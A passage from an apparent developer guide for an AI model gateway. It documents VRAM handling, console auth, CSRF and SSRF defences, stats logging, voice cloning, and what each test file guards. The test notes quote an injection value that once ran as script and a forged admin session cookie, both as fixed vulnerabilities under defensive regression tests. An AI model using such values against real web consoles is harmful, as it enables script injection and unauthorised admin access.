  affinity key. The two records are separate on purpose: `backend_vram_key` is written from
  the free's VERDICT (`_comfy_free` returns one), never from the attempt — a failed or
  skipped free leaves it `None`, and `None` (unknown, or two aliases' sets mixed by a
  job in flight, or a gateway restart — which never empties ComfyUI's VRAM) counts as
  a change. And "awaited" means watched: ComfyUI's `POST /free` only sets two flags
  and answers 200; its single worker reads them after `q.get()`, and `set_flag`'s
  `notify` is LOST while the worker sits in its post-prompt `gc.collect()` — exactly
  when the gateway's /history poll posts the free — so the flag would fire only after
  the NEXT prompt ran. `_comfy_free(settle_s=…)` therefore polls `/system_stats`'
  `torch_vram_total` (torch's reserved pool, what other processes cannot use) and
  re-posts every 2 s until it dropped to ≤ 20 %, else reports False after 30 s
  (`test_run_job_failover.py::ComfyFreeSettles`).
  The after-job free (`_free_comfy_vram`, flag
  `comfy_free_after_job`, default on for shared hosts only — all four host flags and
  their defaults live in ONE table, `scheduler.HOST_FLAGS`, read by `main._host_flag`,
  the console's General tab and its save `backend_host_save2`, which derive "shared"
  from the row's CURRENT facets, never from a hidden form field, and store a flag equal
  to its default as absent) survives for its one
  remaining purpose — a shared box must free even when NO media job follows, or the
  next llama-swap load aborts — and skips when the waiter the scheduler will hand
  this backend next (`_designated_gen_waiter`, so `exclude`/force/LoRA eligibility
  apply) wants the alias its VRAM holds. Asking the scheduler, not scanning the queue
  by alias, is what keeps a waiter excluded from this backend after a failed attempt
  from suppressing the free forever
  (`test_run_job_failover.py::FreeAfterJob`).

## Auth / multi-user

`authenticate()` resolves a Bearer token to a user (`_users_by_key`) or the
master `_MASTER_ADMIN` (the top-level `api_key`); `gate_request()` enforces the
allow-list (`_model_allowed`, incl. whole-backend grants) + quotas and attributes
the call. Bootstrap-open with no users and no master key. `ui_locked()` is the SAME
condition the API uses (any user or a master key) — locking only on an ADMIN credential
left a gateway with only `role: user` accounts API-closed and console-open. The users
editor keeps "someone can sign in" true via `main.admin_change_refusal` (a first
non-admin user, and deleting/demoting/disabling the last enabled admin with a key while
no master key exists, are refused with a `?refused=<code>` banner from the fixed
`_USER_REFUSALS` table); an old store.db already in the users-but-no-admin state stays
locked and the login page names `api_key` in config.yaml as the way in
(`test_ui_lock.py`). The `/ui` console
session is gated by `_ui_guard` once locked: an encrypted cookie (`strict`) carrying
`main.admin_session_tag` — the fingerprint of the credential it was opened with,
re-checked per request, so rotating a key or demoting/deleting an admin ends its
sessions. Before that, `_ui_guard` refuses every CROSS-SITE request to /ui
(`_cross_site`: `Sec-Fetch-Site` other than `same-origin`/`none`, else a foreign
Origin/Referer; no header = curl, passes): POST → 403, GET → a page whose same-origin
*Continue* link opens it — for a VIEW only: every state-changing console route is
POST-only (`admin._POST_ACTIONS`), so for an action URL that page offers no way to run
it. Note `same-site`
counts as foreign — another service on the same IP but another port lands on that page
too, deliberately. Behind a reverse proxy the public host must arrive in `Host` or
`X-Forwarded-Host`, or browsers without fetch metadata get 403 on every POST. Every /ui
response carries `_UI_SEC_HEADERS` (no framing, nosniff); the cookie is
`samesite=strict`, and `Secure` whenever the login came in over HTTPS (`_is_https`: the
URL scheme or `X-Forwarded-Proto: https` — never unconditionally, a plain-http LAN
install would then loop on the login). `login_post` counts failures per client IP
(`_login_fails`, in memory, `_LOGIN_MAX_FAILS` 10 per `_LOGIN_WINDOW_S` 300 s → 429 +
`Retry-After` without checking the key; a good login clears the IP; `X-Forwarded-For`
deliberately ignored, so behind a proxy the limit is shared) — `test_ui_login.py`. All values the console puts into JavaScript go through
`data-*` attributes (`data-confirm` + `_CONFIRM_JS`) or `_js_json` — never
`html.escape` into an inline handler (`test_ui_escaping.py`).

**What clients send is bounded.** `main._BodyLimit` (pure ASGI, added BEFORE
`admin.register` so it sits inside `_ui_guard` — a BaseHTTPMiddleware's task group would
turn its 413 into a 500) caps every body at `max_body_mb` (config, default 200, hot):
Content-Length refused up front, chunked counted in `receive` and raised as
HTTPException(413) from the endpoint's own read. `admin._form`/`_form_multi` read through
`_form_raw` with `_FORM_MAX_BYTES` (16 MB). Client URLs (`_decode_ref_blob` →
`_fetch_ref_url`) are an SSRF-with-readback surface (the bytes come back at
`/v1/jobs/<id>/input/<n>`): every resolved address must pass `ref_addr_blocked` (not
global or multicast = blocked; v4-mapped judged as v4; `ref_url_allow_cidrs` opens
ranges), the request goes to the CHECKED IP with the original Host header and
`sni_hostname` (no second lookup → no rebinding), no redirects, body counted against
`_REF_FETCH_MAX_BYTES`. `/v1/generations` fetches only `images` keys in
`_gen_image_slot_names` (param or label), the image shim only as many `ref_images` as
the alias has slots (`test_ref_url_fetch.py`, `test_body_limit.py`).
The slots are read from the alias's ROUTABLE candidates, so an empty list does not
mean "no slots" when nothing is routable right now: the shims ask `_gen_slotless_error`,
which answers the job path's outage 503 (`_gen_no_route_error`, naming a model-sync
gate when there is one) and keeps the 400 ("has no reference-image inputs" / "does not
support image edits") for an alias that is routable and really has no slot. With every
GPU box of an alias off, the 400 told the client the alias can never take a reference
image, so it never fell back (`test_gen_inputs.py` `NoRouteIsNotNoSlot`).

## Stats recording

Every forward calls `stats.record_call(...)` fire-and-forget via
`asyncio.create_task` — never raises into the request path. **Refused** calls are
recorded too, by the app-wide `HTTPException` handler (`_rejected_call` →
`_record_rejected`): anything turned away before a backend saw it (no healthy
backend, park timeout, quota, unknown alias, bad key) used to leave NO trace at
all, which is precisely the call you go looking for in LLM Calls. Such rows carry
backend `stats.REFUSED_BACKEND` = `(refused)` (defined THERE, not in `main`, because
the aggregates are what must exclude it), an empty `model` (none was ever resolved),
the status, and the reason as the stored response body. That marker is a call-log
entry only: `summary()` keeps it out of `by_backend`/`by_model` — a pseudo-backend
with 0 tokens/0 cost/0 ms says nothing about any backend, and its empty model splits
the alias into two rows — and reports it as `refused_count`/`refused_24h`, which the
Statistic tab shows as its own card (totals and `by_source` still count it: a refused
call is real traffic from that user). `request.state.gw_dispatched` (set in
`_dispatch_over` once an adapter answered, and in `run_generation` right after
`jobs.create`) prevents a second row when an endpoint re-raises an upstream error —
and `gw_alias`/`gw_body`/`gw_endpoint` carry the context the handler cannot see.
The generation arm of that flag is not cosmetic: `gen_done_or_502` raises AFTER a
job ran, so without it a **failed media job** was logged a second time as
`(refused)`, 0 ms, no backend — a request that was in fact served and failed
(measured 2026-08-25). The invariant: once a job row exists, the JOB owns the
outcome; only refusals BEFORE it (no eligible backend, quota, malformed request)
belong in the call log. `admin._call_kind()` partitions that log into
`voice`/`media`/`llm` so each row has exactly one home — media refusals show under
Media Jobs, not LLM Calls. The rule is `stats.KIND_PREFIXES` (endpoint prefixes), and
each list is filled by `stats.recent_calls(kind, …)` filtering IN SQL — the lists used
to take the newest 300 of the whole log and filter afterwards, which left Voice Calls
empty on any busy LLM day, and the Media Jobs tick ran all six `summary()` scans just
for that (≈0.6 s at 300k rows; now one indexed read of `(refused)` rows). The user
pickers read `stats.sources()` (every source, index-only), and `summary()`/`sources()`
are memoised 30 s (`_MEMO_TTL_S`) — the per-call lists never are. A refused row holds what the CALLER chose (model, x-source,
path — before or without auth), so `_clip` cuts each to `_LOG_FIELD_MAX` (200; `_source_of`
cuts x-source for every row) and 401 rows are capped at `_UNAUTH_LOG_PER_MIN` (60) per
minute, the overflow summarised in one log line (`test_rejected_log.py`). The same handler renders `/v1/messages` errors in
Anthropic shape, so that form lives in ONE place. Cost from pricing
cached at discovery (`normalize_pricing`: Together per-million, OpenRouter
per-token, plus OpenRouter's cache prices), computed ONCE in `_record`: the backend's own figure
first (`adapters.reported_cost` — OpenRouter's `usage.cost`, exact to the cent against
its dashboard, incl. discounts and routing the cached listing cannot know), else
`main._cost_usd`, which prices `cache_read`/`cache_write` at their own rate (input
price where none is listed) — a cache read is often 1/50 of fresh input. Streaming records the backend's usage chunk (the adapter always
requests `include_usage` upstream); a backend that reports zeros/nothing
(LocalAI streams all-zero usage — measured) gets gateway estimates instead
(content-delta count ≈ completion tokens, ~chars/4 for the prompt). A stream that
does NOT end normally is recorded too, from the generator's `finally`
(`_record_end`, both the normalized and the Anthropic passthrough stream): status
499 when the client left (Esc in Claude Code — Starlette closes or cancels the body
iterator), 502 when the upstream dropped mid-answer, with the tokens counted so far.
Before, `_record` sat after the `finally` and such calls never reached the log — nor
the month-cost quota, which sums `cost_usd` over every row. The body iterator is an
`adapters._StreamBody`, not the bare generator: an async generator that never STARTED
runs no `finally`, and both bridges yield their own opening event before they read from
the adapter — so a client gone in that window (Esc after a long park; with ASGI 2.4 the
first `send` fails) used to leak the in-flight slot for good, lose the pooled connection
and write no row. `_StreamBody.aclose()` ends such a call itself (499), its finalizer does
the same for a consumer dropped without any close, and `_StreamEnd` makes the end
happen exactly once whoever gets there first. A backend's OWN in-band failure
(OpenRouter's `data: {"error": …}` under HTTP 200, Anthropic's `event: error`) is seen
by the normalizer/sniffer and books 502 — not 200 when it passed through, not 499 when
a bridge stopped on it and closed the source; the Responses bridge fails on any in-band
`error`, including OpenRouter's shape that still carries `choices` with
`finish_reason: "error"` (it used to complete around the truncated text).

## Voice cloning (`/v1/audio/speech`)

Configured non-cloud `tts`/`text2audio` generation aliases are intercepted by
`audio_speech` before native `route()`. Classification reads stored candidates
independent of backend health, so an offline workflow never falls through to chat.
The bridge uses `gate_request(media=True)` and synchronous `run_generation`, retaining
job ownership, queueing, failover, pinned inputs and backend-path permissions.
`input` becomes prompt/text; mapped controls remain in `params`. Library voices use
gateway master bytes uploaded through the existing job-unique file path, not the
native scp path. File classification includes `audio` / `reference_audio`; the backend
therefore needs `comfy_input_dir`. Public reference labels are `reference_audio` (or
a file-valued `voice`) and `reference_text`; explicit transcript beats library default.
Alias transcript defaults are used only for their own selected default voice,
after explicit/library transcript resolution; they cannot leak onto another recording.
`input_audio` uses the existing bounded, URL-policy-aware file decoder and overrides
an alias voice default. Explicit voice IDs target a scalar voice mapping before
falling back to a reference-file mapping. Reference uploads require an identical
internal reference key across all candidates; a misconfigured alias fails before
dispatch rather than dropping a reference on initial selection or failover.

The first actual audio artifact is returned as a FileResponse with job/backend
headers. Explicit response formats must match its MIME; mismatches return 400 without
discarding the completed job. There is no transcoding. A failed job or absent audio
returns 502. Workflow speech belongs to Media Jobs, not a second native Voice Call.
The Voice form retains native model choices and adds stored workflow speech aliases,
with optional language merged into params.

Regression boundaries: `test_comfy_speech.py` guards offline dispatch, invalid text,
non-speech workflows, missing/inconsistent reference mappings and explicit audio
overriding alias voice defaults; `test_voice_playground.py`
guards selection of busy configured workflow aliases without listing music/cloud
generation entries. HTTP/browser smoke uses a protocol fixture, not model inference.


The local voice-cloning TTS backends read `voice` strictly as a
file on THEIR host (no base64/URL/upload API — measured). Cloud TTS such as NanoGPT
instead receives the model-supported voice ID; it does not use reference scp.
The local voice library
(`voiceref/` blobs + store `voice_library`, UI in the Voice sub-tab) therefore
ships references via scp to EVERY target in `voice_ref_hosts` (settings;
comma-separated `user@host:/abs/host/dir`, host-side dirs may differ — docker
mounts), while `voice_ref_dir` is the single model-visible path written into
`voice`; `voice:"lib:<name>"` resolves to the shipped path + ref_text in
`route()`. An empty ref_text is auto-transcribed: local faster-whisper first
(lazy CPU import; the one heavyweight entry in `requirements.txt`), a backend
whisper model as fallback. The playground's synthesis stash (`voice_audio`) and the
call log's stored audio (`call_audio`) are served under the BACKEND's Content-Type from
the /ui origin, so `admin._audio_headers` plays only `audio/*` and turns anything else
(svg, html …) into an `application/octet-stream` attachment, nosniff always
(`test_audio_content_type.py`).

## Tests — what each one guards

Every test file also says this in its own docstring; this is the overview.

- `test_backends_v2_store.py`: host grouping (= `main.backend_host`), facade results
  identical to the old table, idempotent marker-guarded migration, verbatim encrypted
  keys, in-place edits/deletes leaving the row, dual-write/rollback copy, `type:name`
  cache keys, and the NanoGPT identity migration in both orders.
- `test_backend_rows.py`: phase 4 — an existing facet staying in its row on a
  host/URL edit, `host_row` vs the legacy rule for new facets, empty rows persisting,
  create/rename/delete/move (dual-write, host keys staying with the row, managed rows
  protected), the flag list = `scheduler.HOST_FLAGS`, the `get_hosts`/`set_host` facade
  and its rollback copy, the settings-`hosts` migration (match, dropped + ONE log line,
  idempotent, rollback copy intact or removed without dual-write), managed-host
  linkage (linked + renamed when free, empty row, unlink keeps row and facets), and in
  main: flags/labels read from the row (the after-job free through the real rebuild),
  one row = shared whatever the URLs / one IP in two rows ≠ shared, a config-only
  backend claimed by its group_key's row, consistent maps after a move/row delete,
  the managed attachment still by the facet's `host` field, R-W6 over rows, and the
  console rename keeping the row.
- `test_config_backend_import.py`: config.yaml `backends:` → store once — the three
  install shapes (config only / both, store copy kept / store only with the section
  missing, empty or null), hot-reload idempotence (byte-equal rows, also through
  `reload_config`), deleted-in-console stays deleted (also across a restart), a
  console edit not overwritten, a later-added entry imported once with its log line,
  the "no longer read" warning per load, `api_key` encrypted at rest, NanoGPT legacy
  types renamed BEFORE the import, a non-JSON entry / failing import kept from config,
  the import marker hidden from `get_settings`, and `config_backends` assigned
  directly still merging.
- `test_arliai.py`: checkpoint pins, client/default precedence, exact pixel boundary,
  real PNG delivery, malformed results and final uncertain SDNext submits.
- `test_arliai_console.py`: account-specific checkpoint saves, invalid saves preserving
  both stored and typed values, and generation input refusals before a job exists.
- `test_host_concurrency.py`: a host row's cap across facets of different types
  (chat + images), release freeing the slot (and waking parked work), disabled/
  draining facets still counting, `parallel_facets: false` blocking only the sibling,
  facet and host caps both applying, a host without settings unchanged, the
  discovery-interval fallback, host keys surviving facade upsert/delete/move, the
  `set_backend_host_fields` refusals, streams held to EOF, and the
  `concurrency_group` migration (one row, several rows, idempotent).
- `test_wiro.py`: category mapping (realtime/llm skipped), clean-slug ids, signature
  and key-only headers, redaction, value precedence, sample defaults never sent,
  vendor control defaults verbatim, hidden items, slot expansion, task states,
  gateway-convention public names (snake_case, `input_image…`) with wiro ids on the
  wire, wiro ids still accepted as params, collisions keeping wiro's ids.
- `test_wiro_adapter.py`: paginated public `Tool/List`, `limit=1000`, Bearer
  `KEY:SECRET` on chat, signed runs, `task_end` not terminal, credential-free
  downloads, multipart repeats, 400 before any POST, failed exit code final, 96/97
  classes, no re-POST after an uncertain submit, redaction, Kill on cancel.
- `test_lulabs_adapter.py`: defensive create catalog, op-based generation types,
  validation before any paid call, reserved alias options, byte sniffing,
  `stream: false` on chat, quote-capped booking, credential-free redirect target,
  same-id re-POST only, final after `SUBMIT_ATTEMPTS`, first-answer refusal classes,
  redacted failures, lost result not failover-class, uploads + cancel.
- `test_wiro_lulabs_routing.py`: `backend/owner/project` ids, alias-free generation
  with client values only, 400 before paid calls, `@backends` never opening media,
  from-prices, the LU edits shim with a mask, 503 before the first catalog.
- `test_wiro_lulabs_console.py`: account save (vendor URL, forced paid, key never
  rendered), type select, every endpoint saved as alias, native playground fields.
- `test_venice.py`: native parameter precedence, model pins, metadata bounds,
  malformed metadata as input errors, required/reference uploads, structured video
  inputs, secret/data redaction and exact account-charge flags with finite,
  separately denominated balances.
- `test_composite_account.py`: all four composite types in GEN/CLOUD/BILLING and forced
  `paid` by `rebuild_backends`; pending refresh keeps the snapshot, failed one clears the
  callable catalogs but not the display copy; Venice's account-info failure never takes
  the catalogs down; `adopt_state` refused on url/key (wiro: media_url) change, carried
  otherwise with the cache verdict (Venice: URL rule); generate refuses a missing model and
  an EMPTY catalog with zero upstream requests (NanoGPT media side too); chat before the
  first snapshot: wiro/LU 503, Venice 400 (a `models_extra` id forwarded), NanoGPT
  FORWARDED (restart with cached routes); wiro/LU/Venice 400 for a non-chat path/id; a ReadTimeout through
  `_dispatch_over` is a 504 without failover; a billed media task never fails over
  (`_run_job`); NanoGPT's generation preflight 503; console Chat/Media sections, per-side
  badges and ONE table symbol with the counts in its tooltip.
- `test_venice_adapter.py`: atomic typed catalogs, purpose gates (400, not 502),
  token prices, synchronous/async/binary/private delivery, multipart audio, no
  rebilling after uncertain submit or voice upload, credential-free asset
  redirects, post-download cleanup, retrieve/download hiccups and cut-off
  artifacts that never discard a paid queue, content-decided artifact types,
  optional balance-query failures and account-identity-safe state adoption.
- `test_venice_routing.py`: alias-free media delivery, retained chat aliases,
  modality grants, `@backends` never opening account media, a 503 before the first
  catalog, workflow audio tasks in Venice's type families, every billed variant
  delivered, failed-refresh availability, native video durations, and the prompt
  limit in schema/`/v1/models` (strictest over an alias's candidates) plus a 400
  naming length and limit (`test_venice.py` pins `prompt_max_chars` itself).
- `test_venice_console.py`: shared account controls, metadata-native forms,
  optional false values, typed speech inputs, JSON/text result downloads, billing
  signs with preserved model IDs, dynamic filtering, mixed-account assurances,
  correctly denominated balances, no billing claim for unlisted models, same-named
  backends both counted, cloud-account grants, audio-task registration (no silent
  image alias, no 500 on mesh), and composite text models staying under Routing →
  LLM models (not Image models).
- `test_nanogpt.py`: pinned models, current metadata-driven schemas and input limits,
  default/client/native precedence, explicit auto, finite JSON, video seconds,
  redacted media metadata and terminal result parsing.
- `test_nanogpt_text.py`: atomic six-catalog publication/failure/adoption, the last
  complete snapshot kept (in both components) while a refresh is pending, correct
  pricing units, purpose-separated inventories and worker-thread normalization.
- `test_nanogpt_media_adapter.py`: all six protocols through one backend identity,
  real image/video/audio/mesh artifacts, current-model preflight across refresh,
  paid-submit finality, slot/progress cleanup and credential-free CDN redirects
  from the authenticated Sora content proxy.
- `test_nanogpt_console.py`: one backend type, alias-free catalog selection,
  metadata-dependent controls/reference slots, retained/refused forms, optional
  alias suggestions/defaults, explicit false boolean enums, image request limits and video/audio inputs.
- `test_nanogpt_routing.py`: actual image delivery without aliases, six typed
  inventories, prefixed-media chat refusal even during refresh, modality-scoped
  media grants in both directions despite same-named chat aliases, uploaded video/audio retention,
  unchanged-cache route recovery, YAML job activation with startup-only paths,
  alias precedence and account-safe/idempotent store/config name migration,
  including later collisions and orphaned legacy references.
  The media-picker regression covers selected 3D model retention through pending
  and failed discovery, blocked stale routes and successful recovery.
- `test_discovery_cadence.py`: LAN/cloud URL classification, type default cadences,
  own interval beats the default, fast probe skips remote backends, due rules
  (changed adapter polls at once, DOWN retried on `health_check_interval`), a slow
  poll delays nobody and never runs twice, the request path in a transport fault's
  detail without its query, and the long timeout on all six NanoGPT catalogs.
- `test_schema_field_specs_offline.py`: schema `/object_info/{cls}` live fallback
  skipping disabled and discovery-errored backends, treating widgetless classes in
  `_node_types` as known, keeping the unpolled-startup fallback, and aborting
  `ComfyUIAdapter.field_specs_for` after the first transport error; parallel probes
  under a total budget, a failing probe ignored, healthy backend first.
- `test_alias_guide.py`: `guide` / `prompt_template` first-non-empty candidate read and
  omission in `GET /v1/generations/{alias}/schema` (+ `has_guide` in `/v1/models`),
  all-candidate Save / blank key removal / extra-key preservation / 400 length refusal in
  the alias editors, and escaped `<details>` + `data-prompt-template` button without any
  added inline `<script>` in Media and Voice Playgrounds.


`ls tests/test_*.py` is the count of record (seventy-eight files on 2026-10-03). There
is no blanket suite on purpose: each file exists because the mechanism it guards fails
SILENTLY — the result looks plausible, nothing raises.
`test_anthropic_bridge.py`, `test_prompt_cache_auto.py` (breakpoints kept on a public
URL and dropped on a LAN one; the one 400 retry without them on the same slot with one
call-log row, stream included; nothing learned from a second 400 or a 5xx; the verdict
surviving `build_backend_adapters`; an `anthropic` backend untouched),
`test_prune_branch.py` (a
dead-branch prune that cascades one node too far or too few surfaces as an aborted
generation, not an exception), `test_ratelimit_headers.py`, `test_scheduler.py`,
`test_admin_live.py`, `test_err_text.py`, `test_gen_backend_for.py`,
`test_playground_files.py`, `test_meshy.py`, `test_meshy_adapter.py` — plus the four
the Tripo backend brought:
`test_cloudtask.py` (the option-form reader: a field the schema-driven editor loses —
a missing `opt__<key>`, a type parsed wrong — does not error, it silently saves that
key's DEFAULT, so an alias's textures quietly turn off on the next Save);
`test_tripo.py` (the pure builder/parser: a body Tripo REJECTS costs a round trip, but
one it accepts with the wrong face cap, texture bucket or rig type delivers a
plausible WRONG mesh — and a task status treated as "not finished yet" instead of
terminal polls to `max_wait` holding the slot);
`test_tripo_adapter.py` (the run ORDER and the error classes: a rig-check that does
not gate the rig spends 25 credits on an unriggable mesh, a 403/2010 classed as final
stops the failover that would have found the next candidate, and a convert or clip
that quietly goes missing is a smaller delivery than the client asked for);
`test_cloud_editor.py` (the console's kind-neutrality — a job view that renders
nothing for a Tripo run, an editor offering the wrong backends, a type select whose JS
never reveals the cloud option block: all three are silent in the BROWSER).
Newest are the two the execution-fault quarantine brought:
`test_gen_quarantine.py` (the pure fault bookkeeping — a quarantine that never
triggers leaves a broken backend eating every job, one that triggers on an UNPROVEN
fault lets a single bad workflow disable an alias's whole fleet, and a candidate that
gets its probe-once head start back on expiry walks straight to the front again);
`test_run_job_failover.py` (what `_run_job` does with an execution error: every case
ends in a plausible-looking job row — a job dead on the first candidate reads like a
workflow error, a fault charged to the winner idles a healthy backend for 15 minutes,
and a cloud candidate that fails over re-runs a task the vendor already BILLED);
`test_ws_progress.py` (folding ComfyUI's /ws messages into a job's progress: 0.30
BROADCASTS every prompt's progress to every listener, so a missing prompt_id gate
shows a job a stranger's step count — a lying feature, not an absent one — and an ETA
looks plausible whatever it says, which is how timing the steps from job start
predicted 250 s for a 15 s job);
`test_node_profile.py` (whole-workflow progress from recorded node timings: cached
nodes must leave the plan, a foreign profile must give no ETA, the overall ETA replaces
the node's, expanded children book on the display node, the bar never goes backwards
and moves on a clock, only DONE jobs of the alias(+backend) feed a profile);
`test_config_watch.py` (the config hot reload's own watch: `awatch` on the config FILE
keeps a watch on that file's INODE, and sed/vim/most editors save by renaming a sibling
over it — measured 2026-09-08 on a fresh Debian 13 install, one of four edits detected,
then nothing ever again, while the gateway went on serving the config it read first and
said so nowhere; so the test performs the three saves that got it wrong — rename-replace,
an in-place append after it, a second rename-replace — and counts the reloads; plus the
same three through a SYMLINKED config.yaml, the shape the stub-instance harness ships,
where resolving the link before watching leaves the operator's own save — in the lexical
parent — unwatched entirely).
`test_context_length.py` (the `context_length` every `/v1/models` entry carries: a
client that finds none does not error, it ASSUMES one — Oh My Pi 128k — and builds a
33k prompt for a 32k model, so the backend's 400 is the first anyone hears of it
(measured 2026-09-08, glm-5.3-flash on dx10-01); it pins every listing shape
`adapters.extract_context` reads, the `model_context` rule beating the learned value,
the llama-swap enrichment asking `/upstream/<model>/v1/models` for LOADED models only —
asking an unloaded one would load it — the merge that keeps what this poll did not see,
and the MINIMUM a bare id or alias publishes over its backends).
`test_model_pricing.py` (prices before a request: a price is plausible either way, so
the precedence rule > discovery > unpaid 0 > unknown, the alias publishing its DEAREST
backend, `pricing` absent when any candidate is unknown, the per-token strings without
exponents that normalize_pricing reads back, LLM Calls booking through the rule, and the
console labels — an unpriced candidate leaves the upper bound open, never "free").
`test_media_pricing.py` (media from-prices: every catalog shape seen on 2026-11-04 with
the value it must give — the cheapest size/speed/variant, surcharges and settings never
read as the base price, an unpriced or foreign-currency model unknown instead of free,
the alias floor omitted when one backend has none).
`test_media_provider_filter.py` (the Media Playground's provider filter: an alias is
offered under EVERY backend it can run on, a stale `provider=` filters nothing instead
of emptying the picker, and Generate's redirect keeps the filter — each wrong variant
still renders a valid picker, so the next run silently goes elsewhere).
`test_netscan.py` (the LAN scan: a wrong range silently scans nothing or a whole
site, a misclassified server pre-fills a backend the gateway cannot discover, a
"known" match that misses re-offers every backend already there, and a scan that
loads an unloaded model or writes the store would be a side effect nobody asked
for — so it pins address derivation, the cap, every fingerprint branch, the
registered match, one real-socket sweep, the status snapshot and both renderers).
Newest are the two the per-backend model filter brought:
`test_model_filter.py` (the allow/deny globs: a whitelist is one typo away from
matching nothing, and a backend narrowed to zero models stays UP, answers
`/v1/models` with an empty list and reports no error — every symptom then points
elsewhere, an alias with no candidates reading as "all backends busy". It pins the
pure rule, `refresh_backend` applying it to the set the rest of the gateway reads,
and the two reporting rules: a backend that never polled reports NO counts — deriving
`(0, 0)` from its empty set blames the filter for an unreachable host — while the
summary carries the globs themselves, because the editor pre-fills a config-defined
backend from there and a field it omits comes back blank on the next Save);
`test_backend_form_tabs.py` (the facet forms' field groups, for every facet type: a
field rendered outside the groups its form posts is read by nobody (the edit dropped on
Save), one read for a posted group but not rendered is CLEARED on every Save, one
rendered twice saves whichever copy came last; a tab without a pane (or a pane without a
tab) is unreachable, and a redirect's tab must win once and only once. It derives each
group's keys from `backend_save` by AST — every group's reads sit in their own `if
"<group>" in G` block — so a field added there and forgotten in the form fails the
test, not production);
`test_backends_tabs_5b.py` (phase 5b: the `host_state` truth table; the Power tab only
where there is hardware, the power settings saved on the chosen facet only — validated,
a second facet refused until the first is cleared, a facet Save never clearing them, the
legacy full POST still saving them —, every power action back on `tab=power`; the
managed tab (card live, form skipped, the host symbol), every `/ui/hosts/managed/*` host
action POST-only, CSRF-checked and back on the tab of the row its `managed` link names,
Delete leaving the row, "+ New" → managed host → its row's tab; an attached facet's
ports/url/refusals and the `managed` group's round trip; the volume block in the RunPod
tab, its actions back there, a removed facet never touching its volume; nothing but the
scan panel under the table, unlinked hosts / unused volumes named above it; every live
condition; the legacy copy's derived url);
`test_backends_console.py` (the backends v2 phase-5a console: the `facet_state` truth
table, the table without buttons/forms, forms under `data-live-skip` on a live page,
the General save — each field, blank = unset, rename, managed rename refused, GPU
flags only with ComfyUI, defaults never round-tripped — every field group a facet
form does not post keeping its stored values (one test per group, the managed
attachment and power included), the derived URL (`VENDOR_URLS` = adapters' URLs, the
derive table, blank/equal stored "", runtime fill never written back, an override kept,
no default → refused), `+ facet` naming and disabled, Delete backend refused with
facets/managed, a refused save 400 on its own tab as typed, and every new action
POST-only and same-origin);
`test_backends_untouched_save.py` (acceptance on prod-shaped rows — openai LAN and cloud,
anthropic, comfyui with power, meshy, wiro, lulabs, nanogpt, venice, a managed ComfyUI
facet: every Save form of every row, serialised as a browser submits it untouched,
changes no stored field — none added, dropped or retyped, no secret cleared — and
answers 303 to its own row and tab; the Power tab's `pre.tlog` key lines wrap inside
the pane).
`test_current_model.py` (llama-swap's `<backend>/current`: every wrong pick is a
plausible answer — a chat call handed to the embedding model loaded beside it, a pick
against a stale list or a "pick something" fallback that SWAPS a model in, a backend
with nothing loaded taken as a candidate so a parkable call 503s. It pins the parser
and the pick rule, routing incl. park-instead-of-spill, the live refresh, the
allow-list, the catalog and the `loaded` display).
`test_anthropic_endpoint_404.py` (what the gateway SAYS when an Anthropic model is
asked for on a chat path: the explaining 404 read its candidates from `_route_index`,
which holds aliases and BARE ids only, so every `<backend>/<model>` pin fell through to
the generic `503 No healthy backend` — a healthy backend reported as absent, the licence
rule that caused the refusal never mentioned, and a client that does not retry a 404
retrying a 503 forever: measured 2026-09-12 on prod, 3195 of them in three hours from
one agent. It pins both spellings, the messages path where the same empty set really
does mean DOWN, and — the guard on the fix itself — that the boundary stays CLOSED:
only the message changed, `serves_path` still makes that backend no candidate at all).
`test_decision_models.py` (System One on `/v1/systemone`: its caller treats every
failure as "no model" and silently falls back, so a broken route reads as a model that is
never sure. It pins the second OpenRouter listing — decision models are missing from the
normal one —, the `decisions`-modality rule that keeps `*` off chat models, the kept
listing on a failed poll, the whitelist winning over a decision model, `serves_model` in
both directions with the refusal naming the other endpoint, the verbatim body (no
sampling, no reasoning, backend key not hub key), the Decisions-API / llama-swap
`/upstream` URLs, the short timeout, the booked `usage.cost`, the allow-list, and the
`?type=decision|chat` split of `/v1/models`).
And one guards the project's own NAME (`test_project_name.py`): a stale mention of the
pre-rename name left in `deploy.sh` points a deploy at a path that no longer exists, in
`ai-hub.service` at a `WorkingDirectory` that is gone, in the README at a clone URL that
redirects — none of it raises, all of it fails at the worst moment. It walks
`git ls-files` and allows the old name only in `docs/superpowers/`, `docs/archive/`
(history keeps the name of its time) and ONCE each in README.md/CLAUDE.md as the
migration note, and it pins `deploy.sh`'s `DEST`/`SERVICE` against the unit file.
`test_faults.py` (the backend fault log: a log that records nothing, records an ongoing
outage once per POLL, splits one crash into twenty lines or merges two different ones
looks exactly like a healthy fleet — it pins the recording points in `refresh_backend`
and `_dispatch_over` incl. a failover that ends in 200, the bundling, the downtime
clipping and open outage, persistence across a restart, and what Dashboard/Statistic
render).
`test_power_control.py` (backend power control: "Safe to switch off now" is the
operator's only signal to cut power, and a wrong one wedges the host's hotplug — it
pins `parse_result` for every exit code/result incl. garbage stdout, a missing
`safe_to_power_off`, `hotplug_hung` over exit 0 and ssh's 255; the argv being exactly
the fixed command after `-- user@host` with a strict pinned host key; a pin for another
host refusing; pre-click jobs keeping the backend while post-click ones get the named
503; the disable and the `off` run only after in-flight AND pre-click jobs; `busy`
restoring the pre-click `enabled`; hung/unreachable staying disabled; Cancel restoring
routing; no work before the first healthy discovery after `on`; no fault while
`starting`; restart reconciliation never re-running an action; the row's banners and
POST buttons).
`test_ui_session.py` (the /ui session cookie: a forgeable session looks exactly like a
working login. `store.decrypt_secret`'s legacy-plaintext passthrough made a hand-typed
`gw_session={"u":"admin",…}` an admin session (review 2026-09-23), so `_session_user`
decrypts STRICT; and the cookie carries `main.admin_session_tag` — a fingerprint of the
credential it was opened with, re-checked per request — so rotating the master key or
deleting/disabling/demoting an admin revokes its sessions instead of leaving them valid
for 12 h).
`test_ui_escaping.py` (values the console puts into JAVASCRIPT: `html.escape` is decoded
by the browser before an inline handler is parsed, so `_btn`'s old
`onclick="return confirm('…')"` broke on any `'` — the link then deleted WITHOUT asking
— and an unauthenticated `x-source: ::1%'+alert(1)+'` stored as an IP alias ran as
script. Confirm texts are now `data-confirm` read by the one delegated `_CONFIRM_JS`
handler `_page` emits; JSON inside `<script>` goes through `_js_json`, which escapes
`<`/`>`/`&` so a backend-reported model id cannot close the block).
`test_ui_csrf.py` (cross-site requests to /ui: console actions WERE plain GET links
and a `samesite=lax` cookie rides on a cross-site top-level GET — any page the admin
opened could delete users or restart a ComfyUI; bootstrap-open has no cookie at all.
